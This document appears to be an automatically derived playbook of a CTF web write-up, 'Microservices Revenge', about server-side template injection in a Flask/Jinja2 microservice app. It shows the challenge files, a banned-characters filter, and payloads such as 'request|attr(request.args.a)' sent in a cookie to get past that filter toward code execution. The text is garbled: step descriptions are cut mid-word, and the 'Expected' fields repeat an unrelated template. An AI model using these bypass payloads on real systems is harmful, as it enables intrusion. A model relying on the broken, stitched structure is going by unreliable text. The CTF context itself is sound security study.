# Microservices Revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDB99B022FE7046F`
> Repository: siunam321/CTF-Writeups
> Original path: Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Grey Cat The Flag 2023 Qualifiers
**Difficulty:** 

## Description

53 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

53 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for Microservices Revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Home page: In here, it's pretty much the same as the "Microservices" challenge. We can go to the admin page, home page via GET parameter service. In this challenge, we can download a file: docker-compose.yml: In here, we can see there are 4 services: admin, homepage, gateway, flag. To read the flag, we could use the /flag route in flag service: (From /flag_page/app.py) To access the flag service, we can provide GET parameter service with value flagpage: (From /gateway/app.py) /gateway/app.py: Ho

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge)-[2023.05.21|12:17:05(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge)-[2023.05.21|12:17:07(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: admin_page/app.py
  inflating: admin_page/dockerfile
 extracting: admin_page/requirements.txt
  inflating: docker-compose.yml
  inflating: flag_page/app.py
  inflating: flag_page/dockerfile
 extracting: flag_page/requirements.txt
  inflating: gateway/app.py
  inflating: gateway/constant.py
  inflating: gateway/dockerfile
 extracting: gateway/requirements.txt
  inflating: homepage/app.py
  inflating: homepage/dockerfile
 extracting: homepage/requirements.txt
   creating: homepage/templates/
  inflating: homepage/templates/base.html
  inflating: homepage/templates/index.html
```

**Expected:** {% extends 'base.html' %}

{% block alert %}

  This website is under construction, only admins allowed.

{% endblock %}

{% block content %}
Hi {{user | safe}}
You are not an admin
I am still constructing my microservices site. Please come back later
{% endblock %}

### enumeration: Enumeration (command 2)

Home page: In here, it's pretty much the same as the "Microservices" challenge. We can go to the admin page, home page via GET parameter service. In this challenge, we can download a file: docker-compose.yml: In here, we can see there are 4 services: admin, homepage, gateway, flag. To read the flag, we could use the /flag route in flag service: (From /flag_page/app.py) To access the flag service, we can provide GET parameter service with value flagpage: (From /gateway/app.py) /gateway/app.py: Ho

Documented artifact:
version: '3.7'

x-common-variables: &common-variables
   FLAG: <REDACTED_FLAG>

services:
  admin:
    build: ./admin_page
    container_name: radminpage
    networks:
      - backend

  homepage:
    build: ./homepage
    container_name: rhomepage
    networks:
      - backend

  gateway:
    build: ./gateway
    container_name: rgateway
    ports:
      - 5005:80
    networks:
      - backend

  flag:
    build: ./flag_page
    container_name: rflagpage
    environment:
       <<: *common-variables
    networks:
      - backend

networks:
  backend: {}

**Expected:** {% extends 'base.html' %}

{% block alert %}

  This website is under construction, only admins allowed.

{% endblock %}

{% block content %}
Hi {{user | safe}}
You are not an admin
I am still constructing my microservices site. Please come back later
{% endblock %}

### enumeration: Enumeration (command 3)

Home page: In here, it's pretty much the same as the "Microservices" challenge. We can go to the admin page, home page via GET parameter service. In this challenge, we can download a file: docker-compose.yml: In here, we can see there are 4 services: admin, homepage, gateway, flag. To read the flag, we could use the /flag route in flag service: (From /flag_page/app.py) To access the flag service, we can provide GET parameter service with value flagpage: (From /gateway/app.py) /gateway/app.py: Ho

```python
from flask import Flask, Response, jsonify
import os

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", os.urandom(512).hex())
FLAG = os.environ.get("FLAG", "<REDACTED_FLAG>")

@app.route("/")
def index() -> Response:
    """Main page of flag service"""
    # Users can't see this anyways so there is no need to beautify it
    # TODO Create html for the page
    return jsonify({"message": "Welcome to the homepage"})

@app.route("/flag")
def flag() -> Response:
    """Flag endpoint for the service"""
    return jsonify({"message": f"This is the flag: {FLAG}"})

@app.route("/construction")
def construction() -> Response:
    return jsonify({"message": "The webpage is still under construction"})
```

**Expected:** {% extends 'base.html' %}

{% block alert %}

  This website is under construction, only admins allowed.

{% endblock %}

{% block content %}
Hi {{user | safe}}
You are not an admin
I am still constructing my microservices site. Please come back later
{% endblock %}

### exploitation: Exploitation

Armed with above information, we could try to gain Remote Code Execution (RCE) via SSTI! However, we have to bypass the following filter: Note: %25 in URL encoding is %. However, the web application won't encode our input when it's checking the banned_chars. Example of when our payload contains the above characters: According to HackTricks, we can bypass the filter via: Let's do this! Since request object instance is not filtered, we can use that to gain RCE: First, we'll pipe that request objec

```python
# Extra protection for my page.
banned_chars = {
    "\\",
    "_",
    "'",
    "%25",
    "self",
    "config",
    "exec",
    "class",
    "eval",
    "get",
}
```

**Expected:** we see there's a builtins key.

### exploitation: Exploitation (command 2)

Armed with above information, we could try to gain Remote Code Execution (RCE) via SSTI! However, we have to bypass the following filter: Note: %25 in URL encoding is %. However, the web application won't encode our input when it's checking the banned_chars. Example of when our payload contains the above characters: According to HackTricks, we can bypass the filter via: Let's do this! Since request object instance is not filtered, we can use that to gain RCE: First, we'll pipe that request objec

```python
request|attr(request.args.c) #Send a param like "?c=__class__
```

**Expected:** we see there's a builtins key.

### exploitation: Exploitation (command 3)

Armed with above information, we could try to gain Remote Code Execution (RCE) via SSTI! However, we have to bypass the following filter: Note: %25 in URL encoding is %. However, the web application won't encode our input when it's checking the banned_chars. Example of when our payload contains the above characters: According to HackTricks, we can bypass the filter via: Let's do this! Since request object instance is not filtered, we can use that to gain RCE: First, we'll pipe that request objec

Documented artifact:
GET /?service=adminpage&a=application HTTP/1.1
Cookie: user={{request|attr(request.args.a)}}

**Expected:** we see there's a builtins key.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/Microservices-Revenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
